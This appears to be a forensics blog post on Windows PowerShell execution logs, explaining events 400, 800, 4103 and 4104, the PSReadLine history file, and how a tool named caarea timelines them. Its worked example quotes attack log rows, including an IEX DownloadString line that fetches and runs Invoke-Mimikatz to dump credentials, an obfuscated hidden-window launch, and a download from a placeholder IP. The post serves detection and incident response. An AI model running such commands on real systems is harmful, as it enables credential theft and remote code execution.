---
layout: post
title: "PowerShell Execution Logs: 400, 800, 4103, 4104 and the Console History"
date: 2026-12-20 10:00:00 +0100
category: artifacts
section: execution
order: 130
lang: en
ref: windows-powershell-execution-logs
tags: [windows, powershell, execution, artifacts]
description: "Correlating engine logs, script blocks, console history and transcripts."
comments: true
last_modified_at: 2026-12-24 12:00:00 +0100
---

A one-line command can end up split across several 4104 events. The same text can survive in PSReadLine without an individual timestamp. I first identify which component wrote each record.

## Where it lives

| Source | File | Exists when |
|--------|------|-------------|
| Classic log `Windows PowerShell` (provider `PowerShell`) | `Windows PowerShell.evtx` | Always. 400, 403 and 600 are written by default |
| `Microsoft-Windows-PowerShell/Operational` | `Microsoft-Windows-PowerShell%4Operational.evtx` | 4103 needs module logging; 4104 needs script block logging |
| `PowerShellCore/Operational` (PowerShell 7, provider `PowerShellCore`) | `PowerShellCore%4Operational.evtx` | PowerShell 7 is installed |
| Console history (PSReadLine) | `C:\Users\<user>\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt` | PSReadLine is present: by default on Windows 10 and later |

The event log files are in `C:\Windows\System32\winevt\Logs\`. The two settings are GPOs under *Computer Configuration > Administrative Templates > Windows Components > Windows PowerShell*: **Turn on Module Logging** and **Turn on PowerShell Script Block Logging**.

## What it records

| Event | Log | Meaning | Fields that matter |
|-------|-----|---------|--------------------|
| 400 | Classic | Engine started | `HostApplication` (the command line of the host process), `HostVersion`, `EngineVersion` |
| 403 | Classic | Engine stopped | `HostApplication` |
| 600 | Classic | A provider started (`Registry`, `Alias`, `FileSystem`...) | `ProviderName`, `HostApplication` |
| 800 | Classic | Pipeline execution details. Written when module logging is on | `CommandLine`, `UserId`, `HostName`, `HostApplication` |
| 4103 | Operational | Module logging: each command invoked, with its parameter values | `Payload`, `ContextInfo` (user, host application, script name, command name) |
| 4104 | Operational | Script block logging: the text of the code the engine compiles | `ScriptBlockText`, `ScriptBlockId`, `Path`, `MessageNumber`, `MessageTotal` |
| 4100 | Operational | An error, with its context | `Payload`, `ContextInfo` |
| 53504 | Operational | A PowerShell process started its IPC listening thread | PID of the process, AppDomain |

Four mechanisms to know:

- **400 carries the full command line of the host.** `powershell.exe -nop -w hidden -enc ...` appears in `HostApplication` with no extra setting. A 400 with `EngineVersion=2.0` on a modern system means the version 2 engine was requested (`powershell -version 2`); that engine has no script block logging.
- **4104 logs the code after decoding.** A command passed with `-EncodedCommand` is logged as readable text. Code built at run time and executed with `Invoke-Expression` is logged too, as its own block.
- **Suspicious blocks are logged even when script block logging is off.** Since PowerShell 5.0, a block that contains terms from a built-in list is written as 4104 with level Warning.
- **A long script is split.** Several 4104 events share one `ScriptBlockId`; `MessageNumber` and `MessageTotal` give the order.

`ConsoleHost_history.txt` holds the commands typed in an interactive console, one per line, oldest first. It has **no timestamps**. By default it keeps the last 4096 commands. Each user has their own file.

## What the user typed and what the engine processed

You can state:

- The exact code that ran (4104) and the commands with their parameter values (4103).
- The command line of the process that hosted PowerShell (400, 403, 600).
- That a user typed a command in a console (history file), and in which order.

You cannot state:

- **When a history line was typed.** The file has one date: its last modification, which is when the last line was written.
- **That a script did not run** because there is no 4104. Normal blocks are logged only with the setting on.
- **That the history is complete.** It covers interactive consoles only: scripts, scheduled tasks and remote sessions do not write to it. A user can delete the file or run `Set-PSReadLineOption -HistorySaveStyle SaveNothing`.

Retention: each channel overwrites its oldest events when it reaches its maximum size. Script block logging fills the Operational log quickly. Clearing any of these channels leaves event 104 in the System log.

## Worked example

Real rows from the public EVTX-to-MITRE-Attack and DeepBlueCLI collections, as caarea writes them. Columns shown: `timestamp`, `artifact`, `processname`, `pid`, `commandline` (`...` marks text cut here).

| timestamp | artifact | processname | pid | commandline |
|-----------|----------|-------------|-----|-------------|
| `2021-04-30T20:32:08.883639Z` | `evtx:400` | `PowerShell v5.1.19041.906` | 0 | `powershell.exe -exec bypass -noni -nop -w 1 -C & ( $PshOMe[4]+$PshoME[30]+'X')(( (91 , 78,101 ,116 ...` |
| `2021-01-30T09:13:13.000000Z` | `evtx:800` | `ConsoleHost` | 0 | `Add-Type -AssemblyNAme System.IdentityModel` |
| `2021-01-30T09:13:13.309867Z` | `evtx:powershell:4104` | `PowerShell ScriptBlock` | 3432 | `Add-Type -AssemblyNAme System.IdentityModel` |
| `2017-08-30T16:31:57.382827Z` | `evtx:powershell:4104` | `PowerShell ScriptBlock` | 4196 | `IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/mattifestation/PowerSploit/master/Exfiltration/Invoke-Mimikatz.ps1'); Invoke-Mimikatz -DumpCreds` |

- Row 1: the default log alone shows a hidden window (`-w 1`) and code built from character codes.
- Rows 2 and 3 are the same command seen by two logs. The 800 row has `subject_username` = `OFFSEC\admmig`. The 4104 row has the SID of the account in that column, because the event gives only the SID.
- Row 4, with `--hunt`: `hunt = significant`, `hunt_score = 78`, and `hunt_why` starts with `rule CMD-CRED-DUMP (high)` followed by `rule CMD-DOWNLOAD (high)`.

A history file with three lines, with invented values (host `WS01`, user `alice`, file modified at 09:14:22 UTC):

| timestamp | artifact | subject_username | processname | commandline |
|-----------|----------|------------------|-------------|-------------|
| `2026-03-10T09:14:21.999998Z` | `powershell:history` | `alice` | `whoami` | `whoami /all` |
| `2026-03-10T09:14:21.999999Z` | `powershell:history` | `alice` | `net` | `net user bob /domain` |
| `2026-03-10T09:14:22.000000Z` | `powershell:history` | `alice` | `Invoke-WebRequest` | `Invoke-WebRequest http://198.51.100.20/a.ps1 -OutFile a.ps1` |

The three timestamps are the file time, not the time of each command. caarea subtracts one microsecond per earlier line so that the rows keep their order when sorted. `source_file` ends with `:line 1 of 3 (file time)` to say so.

## Reading the CAAREA rows

`artifact` values: `evtx:400`, `evtx:403`, `evtx:600`, `evtx:800`, `evtx:powershell:4100`, `evtx:powershell:4103`, `evtx:powershell:4104`, `evtx:powershell:53504` and `powershell:history`. PowerShell 7 events get the same values.

- 400: `processname` = `PowerShell v<HostVersion>`, `commandline` = `HostApplication`.
- 800: `commandline` = the pipeline's command line, `subject_username` = `UserId`.
- 4103: `processname` = script name or command name, `commandline` = `Payload`.
- 4104: `processname` = `Path` when the block comes from a file, `PowerShell ScriptBlock` otherwise; `commandline` = `ScriptBlockText`. Each part of a split script is one row.
- History: the user comes from the profile folder in the path; `processname` is the first word of the line.

```bash
caarea -d <folder> -o timeline.csv --hunt
```

`--hunt` reads these command lines with the same rules as process command lines (encoded commands, downloads, credential dumping). More in [CAAREA in two minutes](/en/tools/caarea-execution/).

## Quick reference

| Item | Value |
|------|-------|
| Default, no setting | 400, 403, 600 (host command line); 4104 for suspicious blocks |
| Needs module logging | 4103, 800 |
| Needs script block logging | 4104 for every block |
| PowerShell 7 | Provider `PowerShellCore`, its own Operational log |
| History file | `ConsoleHost_history.txt`, per user, no timestamps, interactive only |
| Cleared | Event 104 in System (channels); the history is a file that can be deleted |
| caarea `artifact` | `evtx:400`, `evtx:403`, `evtx:600`, `evtx:800`, `evtx:powershell:<id>`, `powershell:history` |

## When a transcript survives

Look for `PowerShell_transcript.*.txt`. The header records the user, run-as identity, host application and PID. Check whether collection preserved the original mtime. The [transcript reader](/en/artifacts/caarea/windows-transcript/) uses it to estimate the UTC offset.

**References** · [PowerShell](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_logging_windows) · [Start-Transcript](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.host/start-transcript) · [PSReadLine](https://learn.microsoft.com/en-us/powershell/module/psreadline/about/about_psreadline)
